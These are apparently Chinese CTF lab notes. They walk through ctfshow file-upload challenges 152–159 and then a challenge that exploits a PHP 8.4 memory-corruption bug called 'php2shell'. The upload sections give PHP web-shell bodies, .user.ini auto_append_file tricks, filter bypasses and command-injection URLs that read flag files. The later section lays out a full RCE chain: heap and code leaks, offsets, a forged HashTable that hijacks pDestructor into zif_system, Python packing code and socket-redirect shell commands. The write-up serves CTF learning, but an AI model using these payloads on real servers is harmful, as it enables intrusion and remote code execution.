| `include('x.php')` | **执行** | 把文件当 PHP 代码跑一遍 |

#### 二、核心对照表


| 写法 | 谁在执行 | 读到的内容如何处理 | 是否输出 | 返回值 |
| --- | --- | --- | --- | --- |
| `highlight_file()` | PHP 进程 | 加 HTML 着色后写进输出流 | ✅ 自带输出 | `true` / `false` |
| `show_source()` | PHP 进程 | 同上（同一个函数） | ✅ 自带输出 | `true` / `false` |
| `file_get_contents()` | PHP 进程 | 把全文变成字符串返回 | ❌ 不输出 | 字符串 / `false` |
| `readfile()` | PHP 进程 | 直接写进输出流 | ✅ 自带输出 | 字节数 / `false` |
| `system('cat')` | **shell 子进程** | 子进程 stdout 打到页面 | ✅ 自带输出 | 最后一行 / `false` |
| `exec('cat')` | **shell 子进程** | 捕获到数组，不自动输出 | ❌ 默认不输出 | 最后一行 / `false` |
| `passthru('cat')` | **shell 子进程** | 原样输出（含二进制） | ✅ 自带输出 | `null` |
| `include()` | PHP 进程 | **当代码执行**，不是读 | 看文件里有没有 echo | 文件返回值 |


```
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXXX

----WebKitFormBoundaryXXX
Content-Disposition: form-data; name="file"; filename="shell.php"   ← 名字
Content-Type: image/png                                             ← 自称

<?=system('ls');?>                                                  ← body（货物）
----WebKitFormBoundaryXXX--
\


body 内容  →  写进  /upload/shell.php
文件名     →  由 filename="..." 决定


\
filename="shell.php"  →  决定文件"叫什么"
<?=system('ls');?>    →  决定文件"里面装什么"


\
第一步  上传（写）
   POST /upload.php                  ← 请求的是"处理脚本"
   body = 货物
   filename = 货物的名字
        ↓
   服务器把 body 落到 /upload/shell.php

第二步  访问（读/执行）
   GET /upload/shell.php             ← 请求的是"那个文件"
   没有 body
        ↓
   服务器执行 /upload/shell.php，把结果返回浏览器
\


POST /upload.php       ← URL 是 upload.php，所以是"交给处理脚本"
body: 代码

GET /upload/shell.php  ← URL 是 shell.php，所以是"请求那个文件"
没有 body



\URL 路径  →  决定"去哪个房间"
body      →  决定"往房间里放什么"

POST /upload.php   →  去"收件室"，把 body 这个箱子放下
GET /upload/shell.php  →  去"仓库"，把那箱子拿出来用


\


端到端的顺序是：先 POST 放箱子（文件名由 filename 决定，内容由 body 决定），再 GET 取箱子（服务器按后缀决定是执行还是给你下载）。

```
---


### 152
解法一样
![alt text](image-80.png)
![alt text](image-81.png)
### 153
![alt text](image-82.png)
##### 1.**`\u6587\u4ef6\u7c7b\u578b\u4e0d\u5408\u6cd5` 就是「文件类型不合法」。** 上传被直接拒绝了，所以 `/upload/shell.php` 是 404。
##### 2.查询上级目录被拒，证明多加了一层文件名后缀校验
#### 2.换尾缀，看能否绕过
![alt text](image-83.png)
##### 1.<font color="red">成功绕过，但服务器不解析这些后缀只是下载而不是解析。
也可以得出，后端是黑名单校验
黑名单的意思是「只禁止一列固定名字」，而 `php5`、`phtml` 这些名字不在这个列表里，自然就放过了。
</font>

##### 2.原因
`Server: nginx/1.20.1` 这一行说明了原因：nginx 只按自己配置里的规则判断 “哪些后缀算 PHP”，`.php5`、`.phtml` 不在它的匹配列表里，所以这些文件会被当作普通文件返回，浏览器看到不能显示，就弹出下载。

### 2.换多重尾缀
##### 1.原理
```text
filename="shell.php.jpg"
    ↓                          ↓
后端取最后一个点：jpg      nginx 找 .php 结尾
    → 不在黑名单，过          → if 配置是宽松匹配，就执行
```
##### 1.结果返回静态页面
![alt text](image-84.png)
证明
<font color="red">**虽然文件名里包含 `.php`，但 nginx 没有把它交给 PHP；它按 `.png`、`.jpg` 的结尾把文件当作静态文件返回。** 这说明 nginx 的匹配规则是「必须以 `.php` 结尾」：
</font>

### 3.思路
##### 1.就是如何解决，服务器不会解析.php文件但nginx又只匹配.php
### 4.解法一
#### 1.用.user.ini尾缀让服务器再任何 PHP 文件执行之前，先执行我的内容

**难点在于 `.user.ini` 生效的目录：它只对「自己所在目录及子目录」里的 PHP 脚本生效。** `/upload/` 下没有会被执行的 php 文件，所以要把 `.user.ini` 写到根目录：
filename="../.user.ini"        ← 路径穿越，靠后端没过滤../


---

##### 2.假如成功<font color="red">
为什么url访问目标是 `index.php`，而不是 `shell.png`

**因为 `.user.ini` 的作用是 “给 PHP 加默认前置文件”，它需要被一个 PHP 请求读取。且服务器只认index.php这一个php文件故需用他当触发器**
```
index.php   是根目录唯一的"会执行"的 PHP 文件   →  拿它当触发器
shell.png   是真正的载荷（PHP 代码）body里           →  被当触发器的前置文件执行

`shell.png`代码`.png` 能过黑名单，文件能落到磁盘`.user.ini`配置`.ini` 能过黑名单，负责指明 “前置谁”`index.php`触发器服务器本来就执行它，这是唯一的 “开机键”
```

---
![alt text](image-85.png)
但是返回.user.ini
<font color="red">证明路径穿越被过滤了

#### 2.试试双写....//（假如只过滤一次../还会剩一个../）`msg` 的字符串形状，就是后端过滤逻辑的 “指纹”。
</font>
##### 1.一样被过滤
![alt text](image-86.png)

![alt text](image-87.png)
```
https://ada81ef9-.../upload.php   →  Server: nginx/1.20.1   （应用服务，PHP 在这）
https://ada81ef9-.../upload/.../  →  nginx/1.16.1            （另一个服务）
```
### 5.完整解法
```
第一发
    POST /upload.php
    filename="shell.png"    Content-Type: image/png
    body: <?=highlight_file('/var/www/html/flag.php');?>
    /var/www/html/flag.php     ← 直接指向文件，不经过任何路径推断

第二发
    POST /upload.php
    filename=".user.ini"    Content-Type: image/png
    body: auto_append_file=shell.png//auto_prepend_file=shell.png

然后去喝杯水，等 5 分钟

第三发
    GET /upload/index.php
```
```
① POST shell.png
        │
        └─→ 磁盘出现 /upload/shell.png（内容 = <?=...?>）

② POST .user.ini
        │
        └─→ 磁盘出现 /upload/.user.ini（内容 = auto_append_file=shell.png）

③ GET /upload/index.php
        │
        └─→ php-fpm 启动：
              1. 检查 /upload/ 目录有没有 .user.ini   ← 缓存！300 秒才查一次
              2. 有 → 按配置 append shell.png → 执行 shell.png 里的代码 → 输出
              3. 没有 → 只执行 index.php 自己 → 输出 "nothing here"
```
#### 3.服务器完整处理流程
```
① 磁盘上摆好三样：
     /upload/index.php      题目预置，内容是 "nothing here"
     /upload/.user.ini      你写的配置
     /upload/shell.png      你放的载荷

② 你发 GET /upload/index.php
     ↓
③ nginx 看后缀是 .php → 交给 php-fpm
     ↓
④ php-fpm 处理 index.php 之前，先扫这个目录的 .user.ini
     ↓
⑤ 读到 auto_append_file=shell.png
     ↓
⑥ 执行 index.php（输出 "nothing here"）
     再把 shell.png 的内容追加进来执行
     ↓
⑦ shell.png 的内容是 <?=highlight_file('/var/www/html/flag.php');?>
     → 输出 flag.php 的源码
     ↓
⑧ 最终页面 = "nothing here" + flag 源码
```
#### 4.php-fpm是什么
```
nginx        负责判断：“这个请求该谁处理”
php-fpm      负责真正执行 php 脚本

浏览器 → nginx → 看后缀是 .php → 通过 FastCGI 协议把请求转给 php-fpm
                                    → php-fpm 启动一个 PHP 进程去执行
                                    → 结果原样交回 nginx
                                    → nginx 回给浏览器
```
#### 5.处理index.php之前会先扫一遍目录
```
请求进来
  ↓
php-fpm 定位脚本 = /upload/index.php
  ↓
从 /upload/ 目录开始，向上扫到 docroot，找 .user.ini  ← 这一步必须先做
  ↓
把找到的配置合进当前请求的配置表
  ↓
现在才执行 index.php（按新配置：先 prepend/append shell.png）
```

### 6.原因简述(从里往外设，从外往里剥)

访问 `/upload/index.php` 时，PHP 会先读取同目录的 `.user.ini`，按里面的 `auto_append_file=shell.png` 这条配置，在 index.php 执行完之后，再把 `shell.png` 的内容接上来一起执行；而 `shell.png` 的内容是读 flag 的代码，所以最终能看到 flag。
![alt text](image-88.png)

### 154
##### eval是php里面的代码执行函数
eval(字符串)  →  把这段字符串当作 PHP 代码，现场解析并执行
#### 1.解析我的步骤
##### 1.先按原来步骤走抓到包后，在body里拼接eval函数让其能够在地址栏用绝对路径直接访问flag.php
先在文件名为shell.png时
写<?=eval($_REQUEST['a']);?>
再用文件名为.user.ini
写auto_append_file=shell.png
最后在再浏览器访问，/upload/index.php?a=system(%27cat%20/var/www/html/flag.php%27);
##### 2.<font color="red">用他的主要原因
“GET 里的 `php` 不会被检测”，「检测只发生在上传那一步，GET 参数根本不在检测范围里」。</font>
```text
① 上传 shell.png
   body = <?=eval($_REQUEST['a']);?>
   这一刻被检测：内容里没有 php → 通过

② 上传 .user.ini
   body = auto_append_file=shell.png//"auto_append_file"是自动附加文件的意思
   这一刻被检测：内容里没有 php → 通过

③ GET /upload/index.php?a=system('cat /var/www/html/flag.php');
   这一刻**根本没有检测**——文件早传完了，现在是“用”的时候
```
![alt text](image-91.png)
##### 3.注意一定要用查源码，因为

```text
**服务器返回的是纯文本源码：**


nothing here<?php

$flag="ctfshow{...}";


**但它的 `Content-Type` 是 `text/html`，浏览器会按 HTML 解析。**

**浏览器看到 `<?php` 时，会把它当成一个未知的标签或注释（HTML 里的 `<?` 属于 "bogus comment"）并开始忽略，一直吞到 `?>`。** 所以：

nothing here       ←  普通文本，正常显示
<?php ... ?>       ←  被当成 HTML 标签，整段吞掉，不渲染

**结果页面只剩 `nothing here`，flag 放在源码里。**
```
![alt text](image-90.png)

#### 2.补充，如果想要查服务器有哪些文件可以用这些命令查
##### 一、查询目录和文件名的命令表

**所有命令都要放进 `?a=system('...');` 里，单引号和空格需要编码：`%27` 表示 `'`，`%20` 表示空格。**


| 目的 | 命令 | URL 写法 |
| --- | --- | --- |
| 列出当前目录 | `ls` | `?a=system(%27ls%27);` |
| 列出当前目录（含隐藏文件、权限等详细信息） | `ls -la` | `?a=system(%27ls%20-la%27);` |
| 列出指定目录 | `ls -la /var/www/html/` | `?a=system(%27ls%20-la%20/var/www/html/%27);` |
| 递归列出全部子目录 | `ls -R /var/www/html/` | `?a=system(%27ls%20-R%20/var/www/html/%27);` |
| 按文件名搜索 | `find / -name "flag*"` | `?a=system(%27find%20/%20-name%20%22flag%2A%22%27);` |
| 忽略大小写按文件名搜索 | `find / -iname "*fl*g*"` | `?a=system(%27find%20/%20-iname%20%22%2Afl%2Ag%2A%22%27);` |
| 按内容搜索 flag | `grep -r "ctfshow{" /var/www/html/` | `?a=system(%27grep%20-r%20%22ctfshow%7B%22%20/var/www/html/%27);` |
| 读文件 | `cat 文件路径` | `?a=system(%27cat%20/var/www/html/flag.php%27);` |
| 读文件（不带上色） | `tac`、`head`、`tail` | 同上 |
| 读文件（PHP 函数） | `highlight_file('/路径')` | `?a=highlight_file(%27/路径%27);` |

**编码速查：**

```
%27  单引号 '
%20  空格
%22  双引号 "
%2A  星号 *
%7B  左大括号 {
```

##### 二、服务器的目录结构表（`ls -R` 的返回结果）

```
/var/www/html/                       ← 网站根目录
├── flag.php                         ← ★ flag 就在这
├── index.php                        ← 上传页
├── upload.php                       ← 上传接口
├── images/
│   ├── WePayLogo.png
│   └── logo2.png
├── js/
│   └── jquery-3.2.1.min.js
├── layui/                           ← 前端框架（layui）
│   ├── css/
│   │   ├── layui.css
│   │   ├── layui.mobile.css
│   │   └── modules/
│   │       ├── code.css
│   │       ├── laydate/default/laydate.css
│   │       └── layer/default/（图标、loading 动图、layer.css）
│   ├── font/
│   │   ├── iconfont.eot / .svg / .ttf / .woff / .woff2
│   ├── images/face/                 ← 0.gif ~ 71.gif（layui 表情）
│   ├── lay/
│   │   └── modules/                 ← carousel.js / code.js / element.js ...
│   │                                  （20 个 layui 模块 js）
│   ├── layui.all.js
│   └── layui.js
└── upload/                          ← 你的落脚点
    ├── index.php                    ← "nothing here"，.user.ini 的宿主
    └── shell.png                    ← 你的 payload
```

```
### `/var/` —— 可变数据


/var/
├── www/            ← Web 根目录（本题的落脚点）
│   └── html/       ← 站点文件
├── log/            ← 日志
│   ├── nginx/
│   └── php-fpm/
├── run/            ← 运行时 pid、socket
├── lib/            ← 包管理数据
└── tmp/            ← 临时


### `/var/www/html/` —— 网站根


/var/www/html/
├── index.php      入口页
├── flag.php       ★ flag
├── upload.php     接口
├── upload/        上传目录
├── images/        静态图
├── js/            前端脚本
└── layui/         前端框架
```
![alt text](image-92.png)

### 156
![alt text](image-93.png)
##### 1.过滤了“[  ]”,但在php7版本下“{ }”与其等效
![alt text](image-94.png)
![alt text](image-95.png)


### 157
```
① 不带 ;        →  ; 被过滤，删掉（PHP 最后一句可以不带分号）
② 不用 [] {}    →  直接写死命令，不传参
③ 用 fl* 代替 flag.php  →  php 被过滤，用通配符匹配
```

![alt text](image-96.png)
![alt text](image-98.png)

#### 一、先理解一次上传请求分成哪几块

```
POST /upload.php                     ← 地址
Host: xxx                            ← 头
Content-Type: multipart/form-data    ← 头

------boundary
Content-Disposition: form-data; name="file"; filename="shell.png"   ← ① 文件名
Content-Type: image/png                                             ← ② 类型

<?=eval($_REQUEST{'a'});?>                                          ← ③ 内容
------boundary--
```

**一次上传有三样信息：**

```
① 文件名   filename="shell.png"
② 类型     Content-Type: image/png
③ 内容     <?=eval(...)?>   ← body 里空行之后的字节
```

#### 二、正则检查的是第 ③ 块：文件内容

**`upload.php` 里的代码大致是：**

```
// 先拿到“内容”这一段
$content = file_get_contents($_FILES['file']['tmp_name']);

// 再用正则扫它
if (preg_match('/php/i', $content)) {
    echo '{"code":2,"msg":"文件类型不合法"}';
    exit;
}
```

**`$content` 里装的就是你上传的 payload 原文（也就是第 ③ 块）。**

**`preg_match` 会在 `$content` 里寻找是否出现 `php` 这三个字符。找到就拒绝，找不到就放行。**

#### 三、具体每关检查什么


| 题 | 检查内容里的 | 代码 |
| --- | --- | --- |
| 154/155 | `php` | `preg_match('/php/i', $content)` |
| 156 | `[` 和 `]` | `preg_match('/[\[\]]/', $content)` |
| 157 | `{`、`}`、`;` | `preg_match('/[{};]/', $content)` |

**所以只要文件内容里有这些字符，就会被拒绝。**

#### 四、不检查什么

**初学者最容易混淆的：正则**不检查 ** 这些：

```
 URL 参数里的 ?a=system(...)       ← 不检查
 文件名里的 shell.png               ← 不检查（后缀另有单独规则）
 User-Agent、Referer 等头           ← 不检查
 .user.ini 的内容                  ← 不检查（这也是它成为突破口的原因）
```

**这就是为什么：**

```
文件内容不能写 php            → 但 URL 里 ?a=system('cat flag.php') 随便写 php
```

**安全检查只覆盖 “文件内容” 这一条路径，其他路径都没有被检查。**

#### 五、用一个比喻

```
一次上传 = 寄一个包裹

① 包裹单上的名字（filename）
② 包裹单上的分类（Content-Type）
③ 包裹里的东西（内容）

正则 = 安检员只开箱看“包裹里的东西”
```

**你只要保证 “箱子里的东西” 没写 `php`、`[]`、`{}`、`;`，就能过。**

**至于包裹单上写什么（比如 `.user.ini`）、URL 里怎么喊（比如 `?a=...`），安检员根本不看。**

#### 六、一句话

```
正则检查的对象 = 上传文件的“内容字节”
正则不检查的   = 文件名、URL、Header、.user.ini
```

**所以所有绕过，都是在 “让内容里不出现被拦的字符” 上做文章。**

---
## 158
1. **`tac`**：和 `cat` 一样把文件内容打出来，只是**按行倒序**输出。flag 一般就一行，效果和 `cat` 没差别，图它短。被过滤的关键词里没有它。
2. **`../`**：向上跳一级目录。因为这段代码是在 `/var/www/html/upload/` 里被执行的（`.user.ini` 挂在 `upload/index.php` 上），flag 在上一级 `/var/www/html/` 下。
3. **`fla*`**：`*` 是 **shell 的通配符**，不是 PHP 的。PHP 只是把字符串原样交给 `sh -c`，由 shell 把 `fla*` 展开成实际文件名（比如 `flag.php`、`flag.txt`）。
   - 为什么不直接写 `flag.php`？因为过滤规则里有 `php` 这个关键词，写了就被打回；
   - `fla*` 里没有 `php` 四个字母，正则扫不到，但 shell 展开后照样命中那个文件。
4.用<?=system（'tac ../fl*'）?>
![alt text](image-97.png)
## 159
#### 1.本题之前的解法都不行了，过滤了“（），{}”，因此system,eval都用不了
</font>

##### 反引号在 PHP 里叫**执行运算符**，等价于 `shell_exec()`：把中间那段交给 `/bin/sh` 跑，**返回命令的输出字符串**。外面套 `<?=`，就把这个返回值直接 echo 到页面。
```
构造<?=`tac ../fla*`?>
等价于
echo shell_exec('tac ../fla*');
```
![alt text](image-101.png)
#### 1.为什么cat页面上看不到flag要用ctrl+u
假设 `flag.php` 长这样：

```
<?php
$flag = "ctfshow{...}";
?>
```

用 `cat` 输出，页面收到的字节是：

```
<?php
$flag = "ctfshow{...}";
?>
```

浏览器看到 `<?php`：这不是合法 HTML 标签，会被当成 **bogus comment**（伪注释）—— 从 `<?php` 开始，一直吃到**下一个 `>`** 为止，中间全部隐藏；而下一个 `>` 正好在最后一行的 `?>` 里。结果整个 flag 都被卷进注释里，页面上什么都看不到，只能 Ctrl+U 去源码里翻。




####  2`tac` 为什么能看见

`tac` = 按行**倒序**输出，同一份文件变成：

```
?>
$flag = "ctfshow{...}";
<?php
```

- 第一行 `?>`：不是标签开头，浏览器当普通文本，显示 `?>`
- 第二行 `$flag = "ctfshow{...}";`：纯文本，**正常显示（flag 就在这里）**
- 第三行 `<?php`：才开始伪注释，但后面已经没有内容了，吞掉的是空气

所以 flag 落在 "可见文本区"，直接渲染出来。












## 五.邻里交换所 php2shell

### 1.题目与思路

| 项 | 内容 |
|---|---|
| 题目 | 邻里交换所 \| 给好物找个新家 |
| 类型 | Web / PHP 8.4.26 / php2shell（CVE-2026-109618、CVE-2026-109619） |
| 入口 | 静态首页 + `/api/items.php?id=` |
| 结果 | RCE，`www-data` 权限，读环境变量拿 flag |
| Flag | `SYC{f2b620ee-d2a7-4685-b4ac-1efbbed15b5b}` |

**一句话思路**：题目把一台 **PHP 8.4.26 的 `php -S`** 藏在静态页面后面，先用草稿接口把「版本号 + worker 编号」白送给你，剩下的活儿就是照着版本号去打 2026 年 10 月披露的 php2shell。

这题不是常规 Web 业务题，硬啃之前得先接受一个事实：**漏洞在 PHP 内核里，不在页面的代码里。**

---

### 2.摸接口与草稿泄露

#### 1.先看首页
首页是一张纯静态的“邻里交换所”页面，标题「给好物找个新家」，只有首页、`#items`、`#lookup` 三个锚点。三张物品卡片分别指向：

```html
<a href="/api/items.php?id=101">
<a href="/api/items.php?id=102">
<a href="/api/items.php?id=103">
```

请求任意一个：

```bash
curl 'http://.../api/items.php?id=101'
```

```json
{"id":101,"title":"复古木质台灯","status":"available","owner":"林先生 · 2 号楼","description":"..."}
```

<font color="red">`id` 是个字典键，不是数据库主键。这一步先把“它怎么取数据”的形状记下来。</font>

#### 2.先试便宜的：注入、包含，全是 `item_not_found`

| 试的 payload | 返回 |
|---|---|
| `id=101'` | `{"error":"item_not_found"}` |
| `id=101 AND 1=1` | 同上 |
| `id=1 or 1=1` | 同上 |
| `id=../../etc/passwd` | 同上 |
| `id=php://filter/convert.base64-encode/resource=index` | 同上 |

结论：**不是 SQL 注入，也不是直接的 LFI。** `id` 是严格匹配的字典键（做了 `trim`，但引号、空格、`UNION`、`SLEEP()` 全不认）。

<font color="red">这一步的意义：把便宜的路先排掉。后面看到版本号时，我才不会又回头去试注入。</font>

#### 3.把 id 加到 104，草稿自己送上门

```bash
curl 'http://.../api/items.php?id=104'
```

```json
{
  "id": 104,
  "title": "未发布的旧相机",
  "status": "private_draft",
  "owner": "邻里交换所 · 草稿",
  "description": "预览入口尚未公开，勿转发。",
  "preview_path": "/api/media/preview/7d4b1c8e92a6f0435bd0.php"
}
```

![104 号草稿与 preview 探针](./images/weekly/image-62.png)

这就是一道 **IDOR / 草稿泄露**：接口没校验 `private_draft`，把预览入口一起吐了出来。<font color="red">很多题到这里就结束了，这题不是——`preview_path` 只是下一段的门票。</font>

---

### 3.preview 探针

```bash
curl 'http://.../api/media/preview/7d4b1c8e92a6f0435bd0.php'
```

```text
PHP 8.4.26
worker=7
```

多刷几次，`worker` 会在 1、7、8、9、10 之间跳。这个接口没有参数、不读文件，但它给了两条极关键的信息：

1. **PHP 版本 = 8.4.26**；
2. 服务端是**多 worker 的 PHP 进程模型**（后面 `env` 确认 `PHP_CLI_SERVER_WORKERS=4`）。

再补一刀：访问 `/api/flag.php` 返回的 404 长这样：

```html
<h1>Not Found</h1>
<p>The requested resource <code class="url">/api/flag.php</code> was not found on this server.</p>
```

这是 **PHP 内置开发服务器 `php -S`** 的经典 404 模板。<font color="red">到这一步可以确定：不是 Apache mod_php，也不是 FPM，是 CLI server 并且开了多 worker。</font>

#### 为什么 8.4.26 这个数字值得停下来

2026-09-24 发布的 **8.4.26 正好是 php2shell 的最后一个受影响版本**；8.4.27（2026-10-21）才修掉 CVE-2026-109618 / 109619。

受影响范围：

| 分支 | 受影响 | 修复版本 |
|---|---|---|
| 8.2 | `< 8.2.35` | 8.2.35 |
| 8.3 | `< 8.3.36` | 8.3.36 |
| 8.4 | `< 8.4.27` | 8.4.27 |
| 8.5 | `< 8.5.12` | 8.5.12 |

<font color="red">判据：版本号 + SAPI（`php -S`）+ worker 号，三样凑齐。这时我就不再翻页面的业务逻辑了，直接去查这个版本的 CVE。</font>

---

### 4.php2shell 原理

> **名词：RINIT（Request INIT）** —— PHP 处理一个请求的初始化阶段，建 `$_GET`/`$_POST`、初始化 session 都在这里，**早于**路由和业务代码。
>
> **名词：`session.upload_progress`** —— PHP 的一个默认开启的特性：上传文件时，服务端会把上传进度写进 session。它导致 **multipart 的解析和 session 的初始化被提前到 `php_request_startup()` 里**。
>
> **名词：OOM 与 `zend_bailout()`** —— 内存超限时 PHP 不“正常 return”，而是用 `longjmp` 直接跳出去。正常 return 会走清理，`longjmp` 会**跳过一部分清理**。

流程大概是：

```text
php_request_startup()
  └─ php_hash_environment()
      └─ sapi_handle_post()
          └─ rfc1867_post_handler()      // 解析 multipart
              └─ php_session_initialize()
                  └─ php_session_decode()
```

关键点：**只要 `session.upload_progress.enabled=1`（默认就是 1），攻击者发一个带 `PHP_SESSION_UPLOAD_PROGRESS` 的 multipart，PHP 就会在业务代码之前碰 session。**

如果 OOM 恰好发生在「session 数据已发布、清理还没执行」的那一刻，worker 里就留下指向“本次请求堆内存”的全局指针：`PS(id)`、`PS(mod_data)`、`PS(hash_serialize_verifier)` 等等。请求结束后堆被释放，但 worker 是**持久进程**，指针还在原地——这就是跨请求的**悬挂指针 / use-after-free**。

> **名词：UAF（Use-After-Free）** —— 内存已经释放，指针还指着它，后面的人再读/写这块内存，读到的就是“别人的数据”或者能改到不该改的结构。

两个 CVE 的分工：

| CVE | 干了什么 | 修复方式 |
|---|---|---|
| CVE-2026-109618（GHSA-w8hw-w9fx-j79w） | OOM 造成 request 内存状态损坏，shutdown 时读/跳到非法状态 → RCE | 移除 OOM 的 `longjmp`，改成软 OOM + 更高阈值硬 OOM |
| CVE-2026-109619（GHSA-6wmf-4rv5-p3rp） | 悬挂的 session/error/object 全局状态被后续请求消费，UAF → RCE | 在 RINIT 前重置这些全局状态 |

**为什么 `php -S` 特别适合打这个**：

- worker 持久，一个请求 OOM 后不会被杀，继续接下一个请求；
- `session.upload_progress` 默认开；
- 多 worker 是 fork 出来的，**代码段共享**，所以所有 worker 的代码地址（ASLR 基址）一致；
- 目标够“安静”，堆布局很确定，可以一个请求泄、下一个请求用。

> **名词：ASLR** —— 地址空间随机化，每次程序启动把代码/堆/栈放到随机地址。所以要先“泄露地址”，才能构造指向它的 payload。fork 出来的子进程继承父进程的映射，因此基址相同。

`preview` 回显 `worker=N` 的用处就在这：它是“当前请求落在哪个 worker”的探针。实际打的时候堆布局够稳，不必严格钉同一个 worker，但调试时很好用。

---

### 5.利用链四步

公开链（KillaBoi 的 Steal My Bitcoin PoC、djad04 的 deep-dive）把利用分成四段。我基本照搬，只针对这题改了三处适配（后面踩坑里写）。

#### 1.Heap leak：让 `Set-Cookie` 越界读出 256 字节堆

**Producer（A1）** 是一个 multipart 请求，核心字段：

```text
PHPSESSID
PHP_SESSION_UPLOAD_PROGRESS
files[R00000...][a][a]...   （大量嵌套空文件字段）
f0000...（填充字段）
b0000...（大 value）
u00...（burner）
```

它让 PHP 在 `rfc1867_post_handler()` 的 session 编码阶段 OOM。OOM 之后 `PS(id)` 没被重置，`send_cookie=1` 让 PHP 还想写 `Set-Cookie: PHPSESSID=...`，但 `PS(id)` 指向的 `zend_string` 已经被释放/复用。

**Consumer（B1）** 是个小 multipart：51 个 padding 字段 + 一个重复 key + 一个 79 字节的伪造值，把 `PS(id)` 指向的 `zend_string` 头改写成：

```text
len  = 256
data = "L" + ...
```

于是 PHP 生成 `Set-Cookie` 时把这个“字符串”当 256 字节读，**越界读出 256 字节堆内存**，里面是几个 2 MiB 对齐的堆指针，解析出 Zend MM 的 chunk base。

> **名词：chunk** —— Zend 内存管理器按 2 MiB 一块向系统要内存，再切成小块分配。堆地址就是“块基址 + 块内偏移”。

实际输出：

```text
Set-Cookie: PHPSESSID=LAAAA...   （256 raw bytes）
cookie hex: 4c414141...08c78030f208decba0400713547f0000...
CANDIDATE 0x7f5413000000
```

#### 2.Code leak：读出一个函数指针

第二阶段换一个 OOM 形状，让 consumer 把 `PS(id)` 的头改成 `len=16`、`nNextFreeElement=16`，越界读 16 字节：

```text
10 00 00 00 00 00 00 00   30 29 b1 9d ca 55 00 00
```

后 8 字节是代码指针：

```text
zval_ptr_dtor = 0x55ca9db12930
```

**校验**：低 21 位必须是 `0x112930`（PHP 8.4.26 Alpine 构建的指纹）。命中了。

#### 3.算出 `zif_system`

```text
zif_system = zval_ptr_dtor - 0x204BC0
           = 0x55ca9d90dd70
```

代码段 fork 后所有 worker 共享，这个地址可以直接用于 callback。

> **名词：`zif_system`** —— PHP 内部 `system()` 函数的实现入口（`zif_` 前缀 = Zend Internal Function）。拿到它 = 拿到命令执行。

#### 4.伪造 HashTable，劫持 `pDestructor`

最后一步不用再 leak，只要把一个 384 字节的伪造结构送进堆，让它落在可预测地址：

```text
heap_base - DELTA + 0x16D1D8
```

- `DELTA` = 若干个 2 MiB chunk（公开常量 66 个，即 `0x8400000`）；
- `0x16D1D8` 是 chunk 内的固定偏移。

这 384 字节一身三职：

1. **`zend_array` / HashTable 头**：`nTableSize`、`nNumUsed`、`pDestructor`；
2. **fake execute_data**：让 `zend_call_function` 能走通；
3. **`zend_string`**：存放要执行的命令。

```python
struct.pack_into("<Q", buf, 0x30, zif_system)   # pDestructor
struct.pack_into("<Q", buf, 0x70, addr + 0x80)  # fake execute_data
struct.pack_into("<II", buf, 0x80, 1, 0x106)    # zend_string 头
buf[0x98:0x98+len(command)] = command
```

callback 的 multipart 顺序（**顺序是关键**）：

```text
1000 × f[i][x][x]...[x]   // 1000 个嵌套空文件字段，堆布局/OOM fuel
primer                    // 276 字节，offset 104 写入 target 地址
a = 1                     // spacer，触发 zend_hash_real_init_mixed
hold = 384B forged table  // 伪造的 HashTable
K*128000 + "[x]"          // 巨型字段名，触发最后一次 OOM
```

`hold` 必须先被解析并分配；`K` 的分配失败触发 OOM、进入 shutdown；`zend_hash_destroy` 遍历到被 primer 覆盖的 bucket 时，调用 `pDestructor` —— 也就是 `zif_system`。

> **名词：HashTable 的 `pDestructor`** —— 哈希表销毁每个元素时调用的回调函数指针。把它改掉，等于让 PHP 在“正常清理内存”时替我们执行任意函数。
>
> **名词：execute_data** —— 一次函数调用的上下文结构。`zend_call_function` 要读它，所以伪造 HashTable 旁边得摆一个能骗过它的 fake 结构。

---

### 6.命令回显

`zif_system` 的 stdout 默认不回 HTTP 响应（它写到 CLI server 的 stdout）。所以命令得自己找当前 worker 的 TCP socket，把输出重定向过去：

```sh
i=$(awk '$4=="01"{print $10;exit}' /proc/net/tcp*)
f=5
for x in /proc/self/fd/*; do
  [ "$(readlink "$x")" = "socket:[$i]" ] && f=${x##*/}
done
eval "{ ... }>&$f 2>&$f"
```

- `/proc/net/tcp*` 里 `$4=="01"` 是 ESTABLISHED；
- `$10` 是 socket inode；
- 在 `/proc/self/fd` 里找 `socket:[inode]` 对应的 fd；
- 把命令组 stdout/stderr 都重定向到那个 fd。

> **名词：fd（文件描述符）** —— Linux 里一切皆文件，socket 也是一个 fd。找到“我这条 HTTP 连接”的 fd，就能往响应体里塞字节。

因为这是在响应发送过程中执行的，输出会以额外 chunk 混进 body，实测直接在 `http.client` 的 body 里看到：

```text
Fatal error: Allowed memory size ...
PWNED
uid=82(www-data) gid=82(www-data) groups=82(www-data)
```

---

### 7.实操与输出

#### 1.环境

- Python 3.10+，**只用标准库**（`socket`、`http.client`、`struct`、`re`）；
- 不需要 Docker、不需要本地 PHP、不需要 gdb。

```text
exploit/
├── run_all.py
├── calibration.py
├── consumers.py
├── http_framing.py
├── memory_exhaustion.py
├── hashtable_forge.py
└── command.py
```

`run_all.py` 主流程：

```python
heap_base, _ = leak(HEAP_STAGE)      # 1) heap leak
dtor, _ = leak(CODE_STAGE)           # 2) code leak
for chunks in (66, 64, 65, 63, 67, 62, 68):
    status, body, addr = callback(heap_base, dtor, chunks, command)
    if b"PWNED" in body:
        ...
```

#### 2.heap / code leak 的真实输出

![Heap leak / Code leak](./images/weekly/image-63.png)

heap leak 的 producer 响应：

```http
HTTP/1.1 200 OK
Transfer-Encoding: chunked

<b>Warning</b>:  PHP Request Startup: Input variables exceeded 1000. ...
<b>Warning</b>:  PHP Request Startup: Session cookie cannot be sent after headers have already been sent ...
<b>Fatal error</b>:  Allowed memory size of 134217728 bytes exhausted ...
```

consumer 响应：

```http
HTTP/1.1 200 OK
Set-Cookie: PHPSESSID=LAAAAAAAA...%1A%2BP%0C_%A1%BET%A0%40gZX%7F...
```

那 256 字节 cookie 就是堆泄露，解析得 `0x7f5413000000`。

code leak 返回 16 字节：

```text
10000000000000003029b19dca550000
```

```text
len = 16
zval_ptr_dtor = 0x55ca9db12930
低 21 位 = 0x112930  ✅
```

#### 3.callback：N=66 直接命中

```text
N=66 target=0x7f540ad6d1d8 status=200 len=1443 hit=True
```

![伪造 HashTable → RCE → Flag](./images/weekly/image-64.png)

```text
PWNED
uid=82(www-data) gid=82(www-data) groups=82(www-data)
total 68
drwxr-xr-x    1 root root 4096 Nov 17 14:07 .
